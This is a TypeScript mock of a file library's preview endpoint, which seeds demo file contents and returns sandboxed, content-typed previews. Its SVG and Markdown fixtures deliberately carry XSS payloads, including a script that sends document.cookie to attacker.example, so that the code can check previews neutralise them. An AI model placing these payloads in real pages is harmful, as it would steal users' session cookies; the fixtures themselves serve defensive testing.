// What the mock Library's files hold, for previews: the mock keeps sizes,
// not contents, so a seeded file's content is made up from its name, and an
// uploaded one keeps the Blob it was sent. Previews are typed from the
// content as the server types them (see library.proto): images by their
// signatures, SVG by its first element, UTF-8 text without NUL bytes,
// anything else 415.

import { TRUNCATED_HEADER } from "@/api/library-http"

const encoder = new TextEncoder()

/** A small PNG (a window with a sidebar and some text), for the demo images. */
const SAMPLE_PNG_BASE64 =
  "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"

function sampleImage(): Uint8Array<ArrayBuffer> {
  const decoded = atob(SAMPLE_PNG_BASE64)
  const bytes = new Uint8Array(decoded.length)
  for (let i = 0; i < decoded.length; i++) bytes[i] = decoded.charCodeAt(i)
  return bytes
}

/**
 * An SVG that tries everything an SVG may do when it is put into a page: a
 * script, an onload handler, HTML in a foreignObject, an external image and
 * an external stylesheet. Shown as an image (through `<img>`), none of it
 * runs or loads; only the drawing shows.
 */
export const MALICIOUS_SVG = `<?xml version="1.0" encoding="UTF-8"?>
<!-- A logo, and a test of what an SVG preview must never let happen. -->
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="240" height="240" viewBox="0 0 240 240" onload="window.circusSvgOnload = true">
  <script>window.circusSvgScript = true; fetch("https://attacker.example/steal?c=" + document.cookie)</script>
  <style>@import url("https://attacker.example/style.css");</style>
  <defs>
    <linearGradient id="g" x1="0" y1="0" x2="1" y2="1">
      <stop offset="0" stop-color="#6366f1"/>
      <stop offset="1" stop-color="#ec4899"/>
    </linearGradient>
  </defs>
  <rect id="circus-svg-sample" width="240" height="240" rx="48" fill="url(#g)"/>
  <circle cx="120" cy="120" r="64" fill="none" stroke="#fff" stroke-width="16"/>
  <circle cx="120" cy="120" r="18" fill="#fff"/>
  <image href="https://attacker.example/pixel.png" xlink:href="https://attacker.example/pixel.png" width="1" height="1"/>
  <foreignObject width="240" height="40">
    <div xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="window.circusSvgForeign = true"/></div>
  </foreignObject>
</svg>
`

/** A plain icon, for the icons of the demo folder. */
const iconSvg = (n: number) =>
  `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64" viewBox="0 0 24 24" fill="none" stroke="hsl(${(n * 47) % 360} 70% 45%)" stroke-width="2" stroke-linecap="round"><circle cx="12" cy="12" r="9"/><path d="M8 12h8M12 8v8"/></svg>`

/** The demo notes: Markdown with what a preview must render safely (raw HTML, an external image). */
export const NOTES_MARKDOWN = `# Thumbnailer migration notes

The thumbnailer moves from ImageMagick to **libvips**. See the [libvips docs](https://www.libvips.org/API/current/) and the benchmark below.

## Plan

1. Swap the resize call (\`vips_thumbnail\`).
2. Keep the EXIF orientation.
3. Compare the output sizes:

| Format | ImageMagick | libvips |
| --- | ---: | ---: |
| JPEG | 1.8 s | 0.4 s |
| WebP | 2.6 s | 0.7 s |

\`\`\`python
def thumbnail(path: str, width: int = 320) -> bytes:
    image = pyvips.Image.thumbnail(path, width)
    return image.write_to_buffer(".webp[Q=80]")
\`\`\`

![Benchmark chart](https://attacker.example/chart.png)

<script>window.circusMarkdownScript = true</script>
<img src="https://attacker.example/pixel.png" onerror="window.circusMarkdownImage = true">
<b onclick="window.circusMarkdownClick = true">Raw HTML shows as text.</b>

> Relative links like [the config](./config.yaml) stay plain text.
`

const README_MARKDOWN = `# project-archive

A snapshot of the project before the rewrite.

- \`src/\`: the Web UI's sources
- \`docs/\`: guides and design decisions
- \`assets/\`: icons, fonts and screenshots
`

const PYTHON = `"""Makes thumbnails with libvips."""

import sys

import pyvips

SIZES = (160, 320, 640)


def thumbnail(path: str, width: int) -> bytes:
    """Returns a WebP thumbnail of the image at path, width pixels wide."""
    image = pyvips.Image.thumbnail(path, width, crop="attention")
    return image.write_to_buffer(".webp[Q=80]")


if __name__ == "__main__":
    for size in SIZES:
        data = thumbnail(sys.argv[1], size)
        print(f"{size}px: {len(data)} bytes")
`

const typescript = (name: string) => `import { describe, expect, it } from "vitest"

/** ${name}: helpers of the archived Web UI. */
export function ${name.replace(/[^A-Za-z0-9]/g, "_")}(input: string): string[] {
  return input
    .split("\\n")
    .map((line) => line.trim())
    .filter((line) => line !== "")
}

describe("${name}", () => {
  it("drops empty lines", () => {
    expect(${name.replace(/[^A-Za-z0-9]/g, "_")}("a\\n\\nb")).toEqual(["a", "b"])
  })
})
`

const LICENSE = `MIT License

Copyright (c) 2026 Circus authors

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction.
`

const CSV = `size,imagemagick_ms,libvips_ms
160,820,190
320,1240,260
640,1810,410
1280,3020,720
`

/** A build log longer than a preview shows (1 MiB), so its preview is cut. */
function buildLog(): string {
  const lines: string[] = []
  let bytes = 0
  for (let i = 0; bytes < 1.2 * 1024 * 1024; i++) {
    const line = `2026-11-27T09:${String(Math.floor(i / 60) % 60).padStart(2, "0")}:${String(i % 60).padStart(2, "0")}Z [${i % 9 === 0 ? "WARN" : "INFO"}] step ${i}: compiled package circus/internal/pkg${i % 97} in ${(i * 37) % 900} ms`
    lines.push(line)
    bytes += line.length + 1
  }
  return lines.join("\n") + "\n"
}

/** Bytes that are not text (NUL bytes after a signature). */
function binary(signature: string, size = 256): Uint8Array<ArrayBuffer> {
  const bytes = new Uint8Array(size)
  bytes.set(encoder.encode(signature))
  for (let i = signature.length; i < size; i++) bytes[i] = (i * 31) % 7 === 0 ? 0 : (i * 131) % 256
  return bytes
}

/** What a seeded file holds, made up from its name (or path in a folder). */
export function seededContent(path: string): Uint8Array<ArrayBuffer> {
  const name = path.slice(path.lastIndexOf("/") + 1)
  const dot = name.lastIndexOf(".")
  const ext = dot < 0 ? "" : name.slice(dot + 1).toLowerCase()
  if (name === "logo.svg" || path === "docs/design/diagrams/overview.svg") return encoder.encode(MALICIOUS_SVG)
  if (name === "notes.md" && path === name) return encoder.encode(NOTES_MARKDOWN)
  if (name === "README.md") return encoder.encode(README_MARKDOWN)
  if (name === "LICENSE") return encoder.encode(LICENSE)
  if (name === "build.log") return encoder.encode(buildLog())
  switch (ext) {
    case "md":
    case "markdown":
      return encoder.encode(`# ${name.slice(0, dot)}\n\nNotes kept in the archive.\n\n- First point\n- Second point\n`)
    case "py":
      return encoder.encode(PYTHON)
    case "ts":
    case "tsx":
      return encoder.encode(typescript(name.slice(0, dot)))
    case "json":
      return encoder.encode(`{\n  "name": "${name.slice(0, dot)}",\n  "private": true,\n  "version": "0.0.0"\n}\n`)
    case "csv":
      return encoder.encode(CSV)
    case "svg":
      return encoder.encode(iconSvg(path.length))
    case "png":
      return sampleImage()
    case "pdf":
      return binary("%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    case "gz":
      return binary("\x1f\x8b\x08\x00")
    case "parquet":
      return binary("PAR1")
    default:
      return binary("\x00")
  }
}

const MIB = 1024 ** 2
/** The largest image a preview shows. */
export const PREVIEW_IMAGE_MAX = 20 * MIB
/** The largest SVG a preview shows. */
export const PREVIEW_SVG_MAX = 5 * MIB
/** How much text a preview shows. */
export const PREVIEW_TEXT_MAX = 1 * MIB

const startsWith = (bytes: Uint8Array, signature: number[], at = 0) => signature.every((b, i) => bytes[at + i] === b)
const ascii = (text: string) => [...text].map((c) => c.charCodeAt(0))

/** The image type of PNG, JPEG, GIF and WebP content by its signature; null for anything else. */
function imageType(bytes: Uint8Array): string | null {
  if (startsWith(bytes, [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])) return "image/png"
  if (startsWith(bytes, [0xff, 0xd8, 0xff])) return "image/jpeg"
  if (startsWith(bytes, ascii("GIF87a")) || startsWith(bytes, ascii("GIF89a"))) return "image/gif"
  if (startsWith(bytes, ascii("RIFF")) && startsWith(bytes, ascii("WEBP"), 8)) return "image/webp"
  return null
}

/** Valid UTF-8 without NUL bytes, as text; null otherwise. */
function utf8Text(bytes: Uint8Array): string | null {
  if (bytes.includes(0)) return null
  try {
    return new TextDecoder("utf-8", { fatal: true }).decode(bytes)
  } catch {
    return null
  }
}

/** Whether text's first element is <svg>, after an XML declaration, comments and a doctype. */
export function isSvgText(text: string): boolean {
  let rest = text.replace(/^﻿/, "").trimStart()
  for (;;) {
    if (rest.startsWith("<?xml")) {
      const end = rest.indexOf("?>")
      if (end < 0) return false
      rest = rest.slice(end + 2).trimStart()
    } else if (rest.startsWith("<!--")) {
      const end = rest.indexOf("-->")
      if (end < 0) return false
      rest = rest.slice(end + 3).trimStart()
    } else if (/^<!doctype/i.test(rest)) {
      const end = rest.indexOf(">")
      if (end < 0) return false
      rest = rest.slice(end + 1).trimStart()
    } else break
  }
  return /^<svg[\s>/]/.test(rest)
}

/** Where to cut text at most `max` bytes long, on a UTF-8 boundary. */
function utf8Cut(bytes: Uint8Array, max: number): number {
  if (bytes.length <= max) return bytes.length
  let cut = max
  // A continuation byte (10xxxxxx) belongs to the character before it.
  while (cut > 0 && (bytes[cut]! & 0xc0) === 0x80) cut--
  return cut
}

const COMMON_HEADERS = {
  "X-Content-Type-Options": "nosniff",
  "Cache-Control": "private",
}
const SANDBOX = "sandbox; default-src 'none'"
const SVG_SANDBOX = "sandbox; default-src 'none'; style-src 'unsafe-inline'"

const refusal = (status: number, text: string) =>
  new Response(text, { status, headers: { "Content-Type": "text/plain; charset=utf-8", ...COMMON_HEADERS } })

/** The preview endpoint's answer for a file's content, as the server types it. */
export function previewResponse(bytes: Uint8Array<ArrayBuffer>): Response {
  const image = imageType(bytes)
  if (image) {
    if (bytes.length > PREVIEW_IMAGE_MAX) return refusal(413, "the image is too large to preview")
    return new Response(bytes, {
      headers: { "Content-Type": image, "Content-Security-Policy": SANDBOX, ...COMMON_HEADERS },
    })
  }
  // Text is checked on what a preview shows: the first 1 MiB, cut on a character.
  const cut = utf8Cut(bytes, PREVIEW_TEXT_MAX)
  const text = utf8Text(bytes.subarray(0, cut))
  if (text === null) return refusal(415, "this file has no preview")
  if (cut === bytes.length && isSvgText(text)) {
    if (bytes.length > PREVIEW_SVG_MAX) return refusal(413, "the image is too large to preview")
    return new Response(bytes, {
      headers: { "Content-Type": "image/svg+xml", "Content-Security-Policy": SVG_SANDBOX, ...COMMON_HEADERS },
    })
  }
  const headers: Record<string, string> = {
    "Content-Type": "text/plain; charset=utf-8",
    "Content-Security-Policy": SANDBOX,
    ...COMMON_HEADERS,
  }
  if (cut < bytes.length) headers[TRUNCATED_HEADER] = "true"
  return new Response(bytes.slice(0, cut), { headers })
}
